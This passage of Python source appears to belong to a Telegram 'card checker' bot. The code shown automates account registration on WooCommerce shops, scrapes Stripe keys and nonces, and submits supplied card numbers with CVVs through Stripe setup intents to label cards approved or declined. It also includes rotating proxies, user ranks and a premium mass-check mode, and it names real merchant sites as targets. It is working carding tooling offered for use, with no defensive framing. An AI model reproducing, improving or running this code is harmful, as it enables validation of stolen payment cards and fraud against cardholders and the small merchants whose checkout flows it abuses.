        proxy_ip = proxy.split('@')[1] if '@' in proxy else proxy.replace('http://', '')
        logger.info(f"Using proxy: {proxy_ip}")
    else:
        logger.info("No proxy - direct connection")
    
    try:
        # Step 1: Register account and get fresh cookies (Flask style)
        cookies = await register_stripe_account(domain, proxy)
        
        if not cookies:
            return '[Stripe Error] => Error: Failed to register account and get authentication cookies'
        
        logger.info(f"Using fresh cookies for this card")
        
        # Step 2: Use those cookies for the card check
        async with httpx.AsyncClient(timeout=30.0, follow_redirects=True, proxy=proxy, verify=False, cookies=cookies) as client:
            
            # Step 3: Get payment method page WITH authentication
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9',
                'referer': f'{domain}/my-account/payment-methods/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
            }
            
            response = await client.get(f'{domain}/my-account/add-payment-method/', headers=headers)
            
            # Debug: Check if we're logged in
            if 'login' in str(response.url).lower() or 'wp-login' in str(response.url).lower():
                logger.error(f"Redirected to login page - account creation failed")
                return '[Stripe Error] => Error: not logged in (account creation failed)'
            
            # Debug: Log page title
            title_match = re.search(r'<title>(.*?)</title>', response.text, re.IGNORECASE)
            if title_match:
                logger.info(f"Page title: {title_match.group(1)}")
            
            # Check if page shows login form (even at correct URL)
            if 'Username or email address' in response.text or 'name="login"' in response.text:
                logger.error(f"Payment page shows login form - session not maintained")
                return '[Stripe Error] => Error: session expired (not logged in)'
            
            # Extract Stripe publishable key from page
            pk = find_between(response.text, '"publishableKey":"', '"').strip()
            if not pk:
                pk = find_between(response.text, 'pk_live_', '"').strip()
                if pk:
                    pk = 'pk_live_' + pk
            
            if not pk or not pk.startswith('pk_'):
                logger.error(f"Could not find Stripe key on payment page")
                return '[Stripe Error] => Error: no Stripe key found'
            
            logger.info(f"Found Stripe key: {pk[:25]}...")
            
            try:
                # Try multiple nonce patterns
                nonce_patterns = [
                    r'"createSetupIntentNonce":\s*"([^"]+)"',
                    r'createSetupIntentNonce["\s:]+([a-f0-9]+)',
                    r'name=["\']woocommerce-add-payment-method-nonce["\'].*?value=["\']([^"\']+)',
                    r'id=["\']woocommerce-add-payment-method-nonce["\'].*?value=["\']([^"\']+)',
                    r'"add_card_nonce":\s*"([^"]+)"',
                    r'_wpnonce["\'].*?value=["\']([^"\']+)',
                ]
                
                setup_instance = None
                for pattern in nonce_patterns:
                    matches = re.findall(pattern, response.text, re.IGNORECASE)
                    if matches:
                        setup_instance = matches[0]
                        logger.info(f"Found nonce using pattern: {pattern[:50]}... = {setup_instance[:10]}...")
                        break
                
                if not setup_instance:
                    # Check if there's ANY form on the page
                    if '<form' in response.text.lower():
                        logger.error(f"Page has forms but no nonce found")
                        # Try to find any nonce-like value
                        all_nonces = re.findall(r'nonce["\']?\s*[:=]\s*["\']([a-f0-9]{10,})["\']', response.text, re.IGNORECASE)
                        if all_nonces:
                            setup_instance = all_nonces[0]
                            logger.info(f"Found generic nonce: {setup_instance[:10]}...")
                        else:
                            logger.error(f"Setup nonce not found. Page length: {len(response.text)}")
                            logger.error(f"Page snippet: {response.text[:800]}")
                            return '[Stripe Error] => Error: no nonce found (page might be JavaScript-loaded)'
                    else:
                        logger.error(f"No forms found on page - might need JavaScript")
                        return '[Stripe Error] => Error: payment form not loaded'
                
            except Exception as e:
                logger.error(f"Error extracting nonce: {str(e)}")
                return f'[Stripe Error] => Error: {str(e)}'
            
            # Extract Stripe account ID from page
            stripe_account = find_between(response.text, '"accountId":"', '"').strip()
            if not stripe_account:
                stripe_account = find_between(response.text, '_stripe_account":"', '"').strip()
            if not stripe_account:
                # Try to extract from key (format: pk_live_51XXXXX)
                if pk.startswith('pk_live_51'):
                    # Extract account ID: pk_live_51 + AccountID + rest
                    # For pk_live_51Kj3EVH9DYdZ... the account is acct_1Kj3EVH9DYdZ
                    key_part = pk.split('_')[2]  # Get part after pk_live_
                    account_id = key_part[2:15]  # Skip '51' prefix, take next 13 chars
                    stripe_account = f'acct_1{account_id}'
            
            logger.info(f"Stripe account: {stripe_account if stripe_account else 'Not found (will use key default)'}")
            
            # Step 4: Create Stripe payment method
            headers = {
                'accept': 'application/json',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
            }
            
            data = {
                "type": "card",
                "card[number]": cc,
                "card[cvc]": cvv,
                "card[exp_year]": yy,
                "card[exp_month]": mm,
                "allow_redisplay": "unspecified",
                "billing_details[address][postal_code]": "GU32 2DA",
                "billing_details[address][country]": "GB",
                "pasted_fields": "number",
                "payment_user_agent": "stripe.js/f22f608063; stripe-js-v3/f22f608063; payment-element; deferred-intent",
                "referrer": "https://steepvillagehall.org.uk",
                "client_attribution_metadata[client_session_id]": str(uuid.uuid4()),
                "client_attribution_metadata[merchant_integration_source]": "elements",
                "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
                "client_attribution_metadata[merchant_integration_version]": "2021",
                "client_attribution_metadata[payment_intent_creation_flow]": "deferred",
                "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
                "guid": secrets.token_hex(16),
                "muid": secrets.token_hex(16),
                "sid": secrets.token_hex(16),
                "key": pk,
            }
            
            # Don't add Stripe account - let the key handle it automatically
            # This prevents account mismatch errors
            
            response = await client.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
            try:
                response_data = response.json()
                if 'error' in response_data:
                    error_msg = response_data['error'].get('message', 'Unknown error')
                    logger.error(f"Stripe API error: {error_msg}")
                    return f'[Stripe Error] => {error_msg}'
                pm = response_data['id']
            except KeyError:
                logger.error(f"No payment method ID in response: {response.text[:200]}")
                return '[Stripe Error] => Error: no payment method ID'
            except Exception as e:
                logger.error(f"Error creating payment method: {str(e)}")
                return f'[Stripe Error] => Error: creating payment method - {str(e)}'
            
            # Step 5: Create setup intent
            headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': f'multipart/form-data; boundary=----{web}',
                'origin': domain,
                'referer': f'{domain}/my-account/add-payment-method/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
                'x-requested-with': 'XMLHttpRequest',
            }
            
            data = f'''------{web}
Content-Disposition: form-data; name="action"

create_setup_intent
------{web}
Content-Disposition: form-data; name="wcpay-payment-method"

{pm}
------{web}
Content-Disposition: form-data; name="_ajax_nonce"

{setup_instance}
------{web}--'''
            
            response = await client.post(f'{domain}/wp-admin/admin-ajax.php', headers=headers, data=data)
            
            # Log the response for debugging
            logger.info(f"Setup intent response status: {response.status_code}")
            logger.info(f"Setup intent response: {response.text[:500]}")
            
            # Handle edge case: server returns just "0" or other non-JSON
            if response.text.strip() in ['0', '1', '', 'null', 'false']:
                logger.error(f"Server returned invalid/empty response: '{response.text.strip()}'")
                return '[Stripe Error] => Error: Server returned invalid response (possible authentication failure)'
            
            # Parse response - try JSON first
            try:
                json_response = response.json()
                
                # Handle case where JSON parse succeeds but returns non-dict (like int 0)
                if not isinstance(json_response, dict):
                    logger.error(f"Response is not a JSON object, got: {type(json_response)} = {json_response}")
                    return f'[Stripe Error] => Error: Invalid response format from server'
                
                # Check if it's a success (multiple ways)
                if json_response.get('success') == True:
                    return 'Succeeded'
                
                # Some sites return success in the data
                if 'data' in json_response and isinstance(json_response['data'], dict):
                    if json_response['data'].get('status') == 'success':
                        return 'Succeeded'
                    # Check for setup_intent success
                    if 'setup_intent' in json_response['data']:
                        setup_status = json_response['data'].get('setup_intent', {}).get('status')
                        if setup_status in ['succeeded', 'processing', 'requires_action']:
                            return 'Succeeded' if setup_status == 'succeeded' else '3D Secure Required'
                
                # Try to extract error/decline message from various possible locations
                error_msg = None
                
                # Try different JSON paths for error messages
                if 'data' in json_response:
                    if isinstance(json_response['data'], dict):
                        if 'error' in json_response['data']:
                            error_data = json_response['data']['error']
                            if isinstance(error_data, dict):
                                error_msg = error_data.get('message') or error_data.get('code')
                            else:
                                error_msg = str(error_data)
                        elif 'message' in json_response['data']:
                            error_msg = json_response['data']['message']
                
                # Try top-level message
                if not error_msg and 'message' in json_response:
                    error_msg = json_response['message']
                
                # Clean up error message
                if error_msg:
                    # Remove "Error: " prefix if present
                    error_msg = error_msg.replace('Error: ', '').strip()
                    return error_msg
                
                # Check for 3D Secure requirement
                if 'required_action' in response.text or 'authentication_required' in response.text:
                    return '3D Secure Required'
                
                return 'Payment failed - unknown response'
                
            except Exception as e:
                # If JSON parsing fails, try text parsing
                logger.error(f"JSON parse failed: {str(e)}")
                
                # Try to extract message from text
                msg = find_between(response.text, '"message":"', '"')
                if not msg:
                    msg = find_between(response.text, 'Error: ', '"')
                if not msg:
                    msg = find_between(response.text, '"error":"', '"')
                
                return msg if msg else 'Payment failed'
                
    except httpx.TimeoutException:
        return 'Error: Request timeout'
    except httpx.ConnectError:
        return 'Error: Connection failed'
    except Exception as e:
        logger.error(f"Error in stripe_auth2: {str(e)}", exc_info=True)
        return f'Error: {str(e)}'

# Old function removed - keeping for backward compatibility in mass check
async def stripe_charge2(cc, mm, yy, cvv):
    """Wrapper for backward compatibility"""
    return await stripe_auth2(cc, mm, yy, cvv)

async def proxy_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Toggle proxy usage (Owner only)"""
    user_id = update.effective_user.id
    
    if user_id != OWNER_ID:
        await update.message.reply_text(
            "❌ <b>Owner Only!</b>\n\nThis command is only for the bot owner.",
            parse_mode=ParseMode.HTML
        )
        return
    
    global use_proxy
    
    if not context.args:
        # Show status
        status = "🟢 <b>ENABLED</b>" if use_proxy else "🔴 <b>DISABLED</b>"
        proxy_count = len(AVAILABLE_PROXIES)
        current_p = AVAILABLE_PROXIES[current_proxy_index] if AVAILABLE_PROXIES else "None"
        
        await update.message.reply_text(
            f"🔒 <b>Proxy Status</b>\n\n"
            f"Status: {status}\n"
            f"Available Proxies: <code>{proxy_count}</code>\n"
            f"Current: <code>{current_p.split(':')[0] if current_p != 'None' else 'None'}</code>\n\n"
            f"Usage:\n"
            f"/proxy on - Enable proxies\n"
            f"/proxy off - Disable proxies\n"
            f"/proxy status - Show this message",
            parse_mode=ParseMode.HTML
        )
        return
    
    action = context.args[0].lower()
    
    if action == "on":
        use_proxy = True
        await update.message.reply_text(
            "✅ <b>Proxy Enabled!</b>\n\nAll card checks will now use rotating proxies.",
            parse_mode=ParseMode.HTML
        )
        logger.info(f"🔒 Proxy enabled by owner")
    elif action == "off":
        use_proxy = False
        await update.message.reply_text(
            "❌ <b>Proxy Disabled!</b>\n\nCard checks will use direct connection.",
            parse_mode=ParseMode.HTML
        )
        logger.info(f"🔓 Proxy disabled by owner")
    elif action == "status":
        await proxy_command(update, ContextTypes.DEFAULT_TYPE())
    else:
        await update.message.reply_text(
            "❌ Invalid option. Use: /proxy on, /proxy off, or /proxy status",
            parse_mode=ParseMode.HTML
        )

async def chk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Single card check using Stripe (nevawargames.com) - NO COOLDOWN"""
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    rank = get_user_rank(user_id)
    
    logger.info(f"📝 /chk command by @{username} (ID: {user_id}, Rank: {rank})")
    
    if not rank:
        await update.message.reply_text(
            "⚠️ Please register first using /register",
            parse_mode=ParseMode.HTML
        )
        return
    
    if not context.args:
        await update.message.reply_text(
            "❌ <b>Invalid Format!</b>\n\n"
            "📝 Usage: /chk 4532xxxxxxxx1234|12|2025|123",
            parse_mode=ParseMode.HTML
        )
        return
    
    card_string = ' '.join(context.args)
    parts = re.split(r'[|/:\s]+', card_string.strip())
    
    if len(parts) < 4:
        await update.message.reply_text(
            "❌ <b>Invalid Card Format!</b>\n\n"
            "📝 Use: /chk 4532xxxxxxxx1234|12|2025|123",
            parse_mode=ParseMode.HTML
        )
        return
    
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    
    logger.info(f"💳 Checking card (Stripe Auth): {cc[:6]}****{cc[-4:]}|{mm}|{yy}|{cvv}")
    
    # Send processing message
    processing_msg = await update.message.reply_text(
        "⏳ <b>Processing your card...</b>",
        parse_mode=ParseMode.HTML
    )
    
    # Get BIN info
    bin_info = await get_bin_info(cc[:6])
    
    # Check card using stripe
    result = await stripe_auth2(cc, mm, yy, cvv)
    
    logger.info(f"🔍 Result (Stripe Auth): {result}")
    
    # Determine status
    if 'Succeeded' in result or '3D Secure' in result:
        status = "✅ <b>APPROVED</b>"
        status_emoji = "✅"
        logger.info(f"✅ Card APPROVED (Stripe Auth) for @{username}")
    elif 'Error' in result or '[Stripe Error]' in result:
        status = "❌ <b>ERROR</b>"
        status_emoji = "❌"
        logger.warning(f"⚠️ Card ERROR (Stripe Auth) for @{username}: {result}")
    else:
        status = "❌ <b>DECLINED</b>"
        status_emoji = "❌"
        logger.info(f"❌ Card DECLINED (Stripe Auth) for @{username}: {result}")
    
    # Format card for display
    card_display = f"<code>{cc}|{mm}|{yy}|{cvv}</code>"
    
    response = (
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔥 <b>Stripe Check [/chk]</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💳 <b>Card:</b> {card_display}\n"
        f"{status_emoji} <b>Status:</b> {status}\n"
        f"📝 <b>Response:</b> <code>{result}</code>\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"ℹ️ <b>Info:</b> <code>{bin_info['type']} - {bin_info['brand']}</code>\n"
        f"🏦 <b>Bank:</b> <code>{bin_info['bank']}</code>\n"
        f"🌍 <b>Country:</b> <code>{bin_info['country']}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>Checked by:</b> @{update.effective_user.username or 'Unknown'}\n"
        f"🎖 <b>Rank:</b> {rank.upper()}\n"
        f"⚡ <b>No Cooldown!</b>"
    )
    
    await processing_msg.edit_text(response, parse_mode=ParseMode.HTML)

async def mchk_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Mass card check using Stripe (Premium/Owner only) - NO COOLDOWN"""
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    rank = get_user_rank(user_id)
    
    logger.info(f"📝 /mchk command by @{username} (ID: {user_id}, Rank: {rank})")
    
    if not rank:
        await update.message.reply_text(
            "⚠️ Please register first using /register",
            parse_mode=ParseMode.HTML
        )
        return
    
    if rank not in ['premium', 'owner']:
        await update.message.reply_text(
            "❌ <b>Premium Feature!</b>\n\n"
            "This command is only available for <b>Premium</b> and <b>Owner</b> users.\n"
            "Contact the owner to upgrade your account.",
            parse_mode=ParseMode.HTML
        )
        logger.info(f"⛔ Access denied for /mchk by @{username} (Rank: {rank})")
        return
    
    await update.message.reply_text(
        "📋 <b>Mass Card Check Mode (Quick!)</b>\n\n"
        "Please send your cards in the following format:\n"
        "<code>4532xxxxxxxx1234|12|2025|123\n"
        "4532xxxxxxxx5678|01|2026|456\n"
        "4532xxxxxxxx9012|03|2027|789</code>\n\n"
        "💡 <b>Tips:</b>\n"
        "• One card per line\n"
        "• Format: CC|MM|YYYY|CVV\n"
        "• Send /cancel to stop\n"
        "⚡ <b>No Cooldown!</b>\n\n"
        "⏱️ Bot will wait 30 seconds for your input...",
        parse_mode=ParseMode.HTML
    )
    
    context.user_data['awaiting_cards'] = True
    context.user_data['awaiting_cards_type'] = 'mchk'
    logger.info(f"✅ Mass check mode activated for @{username}")

def main():
    logger.info("=" * 50)
    logger.info("🚀 Initializing Braintree Card Checker Bot...")
    
    init_db()
    logger.info("✅ Database initialized")
    
    app = Application.builder().token(BOT_TOKEN).build()
    
    # Command handlers
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CommandHandler("register", register_command))
    app.add_handler(CommandHandler("cmds", cmds_command))
    app.add_handler(CommandHandler("b3", b3_command))
    app.add_handler(CommandHandler("chk", chk_command))
    app.add_handler(CommandHandler("mb3", mb3_command))
    app.add_handler(CommandHandler("mchk", mchk_command))
    app.add_handler(CommandHandler("givepremium", give_premium_command))
    app.add_handler(CommandHandler("removepremium", remove_premium_command))
    app.add_handler(CommandHandler("proxy", proxy_command))
    app.add_handler(CommandHandler("cancel", cancel_command))
    
    # Message handler for mass cards
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_mass_cards))
    
    logger.info("✅ All handlers registered")
    logger.info("=" * 50)
    logger.info("🤖 Bot started successfully! Waiting for commands...")
    logger.info("=" * 50)
    
    print("\n" + "=" * 50)
    print("🤖 Bot started successfully!")
    print("📊 Check console for detailed logs")
    print("📝 Logs are also saved to bot.log")
    print("=" * 50 + "\n")
    
    app.run_polling()

if __name__ == "__main__":
    main()
